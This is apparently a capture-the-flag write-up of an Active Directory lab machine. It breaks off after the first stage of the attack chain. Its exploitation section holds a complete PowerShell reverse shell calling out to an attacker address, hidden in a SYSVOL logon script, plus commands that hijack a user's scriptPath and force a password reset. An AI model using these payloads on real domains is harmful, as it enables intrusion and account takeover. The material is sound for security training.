
# Garfield - Writeup


| | |
| :--- | :--- |
| **Target / Hostname** | `DC01.garfield.htb` (`10.129.244.207`) |
| **Operating System** | Windows Server (Active Directory) |
| **Difficulty** | `Hard` |
| **Operator / Author** | **ANXS3C** |


> **Disclaimer & Terms of Use**
> 
> This writeup is published strictly for **educational purposes, authorized security research, and defensive awareness**. All techniques, commands, and exploitation steps documented herein were performed exclusively within a controlled, authorized virtual lab environment (**Hack The Box**).
> 
> **Do not** attempt to apply these methods against any system, network, or infrastructure without explicit, prior written authorization from the system owner. Unauthorized access to computer systems is illegal. The author (**ANXS3C**) assumes no responsibility or liability for any misuse, damage, or legal consequences resulting from the information provided in this repository.

<img src='./imgs/GARFIELD.png'>

## Machine info

As is common in real life pentests, you will start the Garfield box with credentials for the following account `j.arbuckle` / `Th1sD4mnC4t!@1978`

## About
Garfield is a hard-difficulty Windows Active Directory machine that focuses on `ACL abuse` and `RODC misconfigurations`. Starting from a low-privileged domain user, we identify **writable attributes** through manual **ACL enumeration** and exploit the `scriptPath property` to gain **code execution**. 

**The attack chain** progresses through **password reset abuse**, followed by **RODC attribute manipulation**, ultimately leading to extraction of privileged credentials and **full domain compromise**


## Reconnaissance
**Discover open ports**

I started by performing a full TCP port scan against the target

```bash
nmap -Pn -vv --min-rate 5000 -p- --open $target -oN open-ports
```

```bash
.
..
Discovered open port 135/tcp on 10.129.244.207
Discovered open port 3389/tcp on 10.129.244.207
Discovered open port 139/tcp on 10.129.244.207
Discovered open port 53/tcp on 10.129.244.207
Discovered open port 464/tcp on 10.129.244.207
Discovered open port 445/tcp on 10.129.244.207
Discovered open port 3268/tcp on 10.129.244.207
Discovered open port 389/tcp on 10.129.244.207
Discovered open port 593/tcp on 10.129.244.207
Discovered open port 636/tcp on 10.129.244.207
Discovered open port 88/tcp on 10.129.244.207
..
.
```

I extracted their port numbers and stored them in a comma-separated variable
```bash
ports=$(cat open-ports | tail -n +2 | awk -F '/' '{print $1}' | tr '\n' ',' | sed 's/,,$//')
```

<img src='./imgs/extracted-ports-enum.png'>

<br>

**identify services, versions and informations**

I performed a targeted scan to enumerate the exposed services, determine their versions, and retrieve information
```bash
nmap -Pn -vv -sC -sV --min-rate 5000 --max-retries 3 -p $ports $target -oN serv-vers-infos.txt
```
```bash
Target_Name: GARFIELD
NetBIOS_Domain_Name: GARFIELD
NetBIOS_Computer_Name: DC01
DNS_Domain_Name: garfield.htb
DNS_Computer_Name: DC01.garfield.htb
DNS_Tree_Name: garfield.htb
Product_Version: 10.0.17763
System_Time: 2026-11-01T08:45:28+00:00
Service Info: Host: DC01; OS: Windows;
Microsoft Windows Kerberos (server time: 2026-11-25 20:34:30Z)

```
---

### Configuring Domain Name Resolution

After identifying the target as an Active Directory Domain Controller, I added its **hostname** and fully qualified domain name (**FQDN**) to my local **/etc/hosts** file, This allowed me to resolve the domain and DC hostname locally without relying on external DNS resolution

```bash
sudo echo "$target garfield.htb DC01.garfield.htb" | sudo tee -a /etc/hosts
```
<br>

### Identifying and Correcting Kerberos Clock Skew

Before proceeding with Kerberos enumeration, I checked the time synchronization **between** my attacking machine and the Domain Controller

`Kerberos` relies on `time synchronization` between the `client` and the `Domain Controller` to validate `authentication timestamps` and prevent `replay attacks`, by default, active directory allows a maximum clock difference of 5 minutes. If this threshold is exceeded, `Kerberos authentication` may fail even when valid credentials are provided, resulting in errors such as `KRB_AP_ERR_SKEW`

During service enumeration, I identified the Domain Controller's system time:

```bash
timedatectl
ntpdate -q $target 
```
my local machine reported : 03:12:47 <br>
targeted machine reported : 08:45:28 

**calculating the clock skew** :<br> 
`clock skew` = (08:45:28 - 03:12:47) = 05:32:41 

Domain Controller: 08:45:28<br>
Attacking Machine: 03:12:47<br>
Clock Skew:        05:32:41<br>

This indicated a clock difference of 5 hours, 32 minutes, and 41 seconds, significantly exceeding the default **Kerberos tolerance** of 5 minutes. 
Therefore, I needed to synchronize my attacking machine's clock with the Domain Controller before performing Kerberos-based enumeration and authentication

I disabled the local `NTP` synchronization service:
```bash
sudo timedatectl set-ntp false
```

I then synchronized my local system clock with the **NTP server** running on the target **Domain Controller** to prevent **Kerberos clock skew** issues:
```bash
sudo ntpdate -u $target
```
<br>

---

## SMB Enumeration

### Checking SMB Connectivity and Authentication

After synchronizing my system clock with the Domain Controller, I moved to SMB enumeration to identify **accessible shares**, validate the discovered **credentials**, and inspect potential **access** control weaknesses.

I first checked whether the SMB service was reachable on TCP port 445:

```bash
nc -vz $target 445
```

I verified the provided credentials

```bash
nxc smb $target -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978'
```
<img src='./imgs/smb-enum1.png'>

## Enumerating SMB Shares

After validating the credentials, I enumerated the available SMB shares using smbclient:

```bash
smbclient -L //$target/ -U 'j.arbuckle'
```
<img src='./imgs/smb-enum2.png'>

I also used smbmap to inspect share permissions and identify which resources were accessible to the authenticated user

```bash
smbmap -H $target -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978'
```
<img src='./imgs/smb-enum3-1.png'>
<img src='./imgs/smb-enum3-2.png'>

Since `SYSVOL` is a standard Active Directory share used to distribute domain-related policies and `scripts`, I investigated its **contents** and **permissions**.

<br>

### Investigating Directory and File ACLs / SYSVOL Share Permissions

I used **smbcacls** to enumerate the Access Control Lists (ACLs) associated with the domain's scripts directory.
```bash
smbcacls //$target/SYSVOL 'garfield.htb/scripts' -U 'j.arbuckle'
```
<img src='./imgs/smb-enum-acls1.png'>

`ACL:GARFIELD\IT Support:ALLOWED/OI|CI/RWXD`

OI (Object Inherit): permissions can be inherited by files<br>
CI (Container Inherit): permissions can be inherited by subdirectories<br>
RWXD: represents read, write, execute, and delete permissions<br>

This entry indicated that the `IT Support group` had an **allowed access control entry on the scripts directory**

This finding was particularly interesting because `write permissions on SYSVOL scripts` could potentially provide **an opportunity to modify domain-distributed scripts**, depending on the effective permissions and how those scripts are executed

I therefore continued investigating the script's contents and the effective permissions on the individual file to determine whether this access could be leveraged as an attack vector

<br>

I verified the membership group via ldap

```bash
ldapsearch -x -LLL -H ldap://garfield.htb -D 'j.arbuckle@garfield.htb' -W -b 'DC=garfield,DC=htb' '(sAMAccountName=j.arbuckle)' sAMAccountName MemberOf
```

<img src='./imgs/ldap-enum2-1.png'>

`j.arbuckle` > `memberOf: CN=IT Support,CN=Users,DC=garfield,DC=htb`

(as a result of ldap enumeration, the current user `j.arbuckle` **is a member of IT support' group**)

<br>

I then connected directly to the SYSVOL share to inspect its contents:

```bash
smbclient //$target/SYSVOL -U 'j.arbuckle'
```
<img src='./imgs/smb-enum4.png'>

After locating `printerDetect.bat`, I downloaded it for offline inspection:

```bash
get scripts\printerDetect.bat /tmp/printerDetect.bat
```
<img src='./imgs/smb-enum4-1.png'>

<br>

I identified the downloaded file type and reviewed its contents:

```bash
file printerDetect.bat 
cat -n printerDetect.bat
```

<img src='./imgs/smb-enum-file1.png'>
<img src='./imgs/smb-enum-file1-1.png'>

<br>

---

## LDAP Enumeration

### Identifying LDAP Exposure and Authentication

I checked whether the ldap service was accessible on port 389:
```bash
nc -vz $target 389
```

I then verified the authentication access using the provided credentials:

```bash
nxc ldap $target -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978'
```
<img src='./imgs/ldap-auth-nxc.png'>

### Discovering the Domain Naming Context

Before querying individual objects, I identified the ldap naming contexts to determine the directory's Base DN

```bash
ldapsearch -x -LLL  -H ldap://$target -b "" -s base "namingContexts"
```

### Enumerating Domain Users

I queried Active Directory for objects matching the person category and user object class

```bash
ldapsearch -x -LLL  -H ldap://$target -D 'j.arbuckle@garfield.htb' -W  -b "DC=garfield,DC=htb" "(&(ObjectCategory=person)(ObjectClass=user))"
```

To extract only the usernames, I requested the sAMAccountName attribute:
```bash
ldapsearch -x -LLL  -H ldap://$target -D 'j.arbuckle@garfield.htb' -W  -b "DC=garfield,DC=htb" "(&(ObjectCategory=person)(ObjectClass=user))" sAMAccountName | grep -i samaccountname
```
<img src='./imgs/ldap-enum-users.png'>

I saved the discovered usernames into a file for subsequent enumeration:
```bash
ldapsearch -x -LLL  -H ldap://$target -D 'j.arbuckle@garfield.htb' -W  -b "DC=garfield,DC=htb" "(&(ObjectCategory=person)(ObjectClass=user))" sAMAccountName | grep -i samaccountname | tail -n +1 | awk -F ':' '{print $2}'  > users.txt
```
<img src='./imgs/ldap-enum-users-2.png'>
<img src='./imgs/ldap-enum-extracted-users.png'>

<br>

I also queried the individual account to inspect its directory attributes:

```bash
ldapsearch -x -LLL  -H ldap://$target -D 'j.arbuckle@garfield.htb' -W  -b "DC=garfield,DC=htb" "(&(ObjectCategory=person)(ObjectClass=user)(samaccountname=j.arbuckle))" 
```
<img src='./imgs/ldap-enum-user1-attributes.png'>

### Enumerating Group Memberships

During SMB enumeration, I identified that j.arbuckle belonged to the IT Support group.

I verified this relationship directly through LDAP:

```bash
ldapsearch -x -LLL  -H ldap://$target -D 'j.arbuckle@garfield.htb' -W -b "DC=garfield,DC=htb" '(&(objectCategory=person)(objectClass=user)(sAMAccountName=j.arbuckle))' memberOf
```
The query returned:
`memberOf: CN=IT Support,CN=Users,DC=garfield,DC=htb`

This confirmed that j.arbuckle was a member of IT Support, establishing a relationship between the authenticated account and the group previously identified in the SYSVOL ACL

I then retrieved the full attributes of the IT Support group to investigate its configuration and membership:
```bash
ldapsearch -x -LLL  -H ldap://$target -D 'j.arbuckle@garfield.htb' -W -b 'DC=garfield,DC=htb' '(&(objectClass=group)(cn=IT Support))' '*' '+'
```

### Enumerating Domain Computers

I enumerated computer objects to identify domain-joined systems and understand the infrastructure exposed through Active Directory
```bash
ldapsearch -x -LLL  -H ldap://$target -D 'j.arbuckle@garfield.htb' -W -b 'DC=garfield,DC=htb' '(objectClass=computer)' sAMAccountName
```
<img src='./imgs/ldap-enum-domain-controllers.png'>

<br>

I continued my enumeration using bloodhound

---

<br>

## Bloodhound Enumeration

After completing SMB, RPC, and LDAP enumeration, I moved to bloodhound to map the Active Directory environment and identify relationships between users, groups, computers, and domain objects

My objective was to analyze the domain's attack paths, identify privilege relationships, and discover potentially exploitable permissions that were not immediately obvious through traditional enumeration

### Collecting Active Directory Data


```bash
bloodhound-python -ns 10.129.244.207 -d garfield.htb -dc DC01.garfield.htb -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978' -c All
```
<img src='./imgs/bloodhound-enum1.png'>

After collection, I compressed the generated JSON files into an archive for importing into BloodHound:
```bash
zip -j bloodhound-json-res.zip bloodhound-json-res/*.json 
```

### BloodHound

I started the Neo4j database service, which BloodHound uses as its graph database backend, and launched the bloodhound interface
```bash
sudo neo4j start
bloodhound
```

<img src='./imgs/bloodhound-enum-domain-users.png'>
<img src='./imgs/bloodhound-enum-l-wilson-priv-on-l-wilson-adm.png'>
<img src='./imgs/bloodhound-enum-l-wilson-adm-priv-on-rdodc01.png'>
<img src='./imgs/bloodhound-enum-l-wilson-adm-priv-on-rdodc01-1.png'>


## Enumerating Writable Active Directory Objects

In addition to graph analysis, I used bloodyAD to identify Active Directory objects and attributes that the authenticated user could potentially modify

I restricted the query to user objects using --otype USER and enabled detailed output to inspect the writable attributes and associated permissions

```bash
bloodyAD -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978' -d garfield.htb --host $target get writable --otype USER --detail
```

<img src='./imgs/bloodyad-enum-writeable1.png'>
<img src='./imgs/bloodyad-enum-writeable1-1.png'>
<img src='./imgs/bloodyad-enum-writeable1-3.png'>


## Enumeration Results :

The results revealed that `j.arbuckle had write permissions on the scriptPath attribute` of several user objects, including Guest, krbtgt_8245, Liz Wilson, and Liz Wilson ADM

This identified additional potential `ACL misconfigurations` that could be investigated for **privilege escalation** or **lateral movement**

During ACL enumeration, I identified two ACL abuse opportunities:

`ACL abuse 1` (SMB Share / File System ACL) (smbcacls)

I discovered that the **GARFIELD\IT Support group** had **RWXD permissions** on the **scripts directory** within the **SYSVOL share**. These permissions provided read, write, execute, and delete access, making the directory worth investigating for potential logon script abuse

`ACL abuse 2` (Active Directory Object ACL) (bloodyad)

I identified that **j.arbuckle had WriteProperty permissions over the scriptPath attribute** of multiple user objects, including Liz Wilson ADM

since scriptPath is associated with user logon scripts, this represented a potential opportunity to investigate `logon script abuse`, particularly against the Liz Wilson ADM account

These two misconfigurations presented a clear attack path: uploading a malicious payload to the writable `SYSVOL\scripts` directory and modifying the `scriptPath` attribute of a privileged user like Liz Wilson ADM to execute it upon logon

<br>

---

## Exploiting Logon Script Abuse (Privilege Escalation)

To chain the two identified ACL misconfigurations, I created a malicious batch logon script (`printerDetect.bat`) containing a Base64-encoded PowerShell reverse shell and configured the target user's `scriptPath` attribute to execute it upon logon

### Weaponization

To exploit the writable `SYSVOL` share, I generated a PowerShell reverse shell payload and encoded it in **UTF-16LE Base64** to prevent character escaping issues inside a batch script:


```bash
PSCMD='$client = New-Object System.Net.Sockets.TCPClient("10.10.14.158",9292);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()'
```
```bash
ENC_PSCMD=$(echo -n $PSCMD | iconv -t UTF-16LE | base64 -w 0)
```

Next, I embedded the encoded command inside `printerDetect.bat` so it executes silently when triggered:

```bash
cat << EEE > printerDetect.bat
@echo off
powershell -nop -noni -w hidden -ep bypass -enc $ENC_PSCMD 
EEE
```

<img src='./imgs/weaponization.png'>

### Delivery

I connected to the `SYSVOL` share, removed the original and put new script

```bash
smbclient //garfield.htb/SYSVOL -U 'j.arbuckle%Th1sD4mnC4t!@1978' -c 'recurse ON; prompt OFF; cd garfield.htb/scripts; del printerDetect.bat'

smbclient //garfield.htb/SYSVOL -U 'j.arbuckle%Th1sD4mnC4t!@1978' -c 'recurse ON; prompt OFF; cd garfield.htb/scripts; put printerDetect.bat'
```

<img src='./imgs/del-old-put-new.png'>

### Hijacking the Target User's scriptPath Attribute

<!--
before set scripthPath for l.wilson:

<img src='./imgs/before-set-scriptPath-object-on-lizwilson.png'>

<br>
-->


I abused `j.arbuckle`'s `WriteProperty` permissions to update `scriptPath` attribute of **l.wilson**, so that it pointed to the newly uploaded `printerDetect.bat` file:

```bash
bloodyAD -d garfield.htb --host $target -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978' set object 'CN=Liz Wilson,CN=Users,DC=garfield,DC=htb' scriptPath -v printerDetect.bat
```
<img src='./imgs/set-scriptpath-to-target-user.png'>

<br>

scriptPath for l.wilson was added :

<img src='./imgs/after-set-scriptPath-object-on-lizwilson.png.png'>

## Lateral Movement to (l.wilson)

After setting up listener on port 9292 and waiting for the target user's logon event to trigger the script

As result I received a reverse shell connection as `GARFIELD\l.wilson`, successfully achieving lateral movement:

<img src='./imgs/lateralmovement1.png'>

<br><br>


---

## Privilege Escalation (`l.wilson` to `l.wilson_adm`)

### BloodHound Analysis: 

After compromising l.wilson, I reviewed her outbound object control permissions and discovered that `l.wilson` has the **`ForceChangePassword`** privilege over the administrative account `l.wilson_adm`.

<img src='./imgs/bloodhound-enum-l-wilson-priv-on-l-wilson-adm.png'>
<br>

This privilege allows me as l.wilson to reset the password of target user without knowing their current password

### Resetting `l.wilson_adm`'s Password

From l.wilson session, I reset password of l.wilson_adm:

```powershell
$npassw = ConvertTo-SecureString 'RedTeam@2026' -AsPlainText -Force
Set-ADAccountPassword -Identity l.wilson_adm -NewPassword $npassw -Reset
```

<img src='./imgs/reset-passw-of-lwilsonadm.png'>

## Lateral Movement to (l.wilson_adm)

```bash
evil-winrm -i $target -u 'l.wilson_adm' -p 'RedTeam@2026'
```

<img src='./imgs/lateral-movemnt2.png'>

<br>

> **Current Attack Chain Status:** `j.arbuckle` -> `l.wilson` -> `l.wilson_adm`




---

<br><br>

(I will share the next part of this writeup next week)
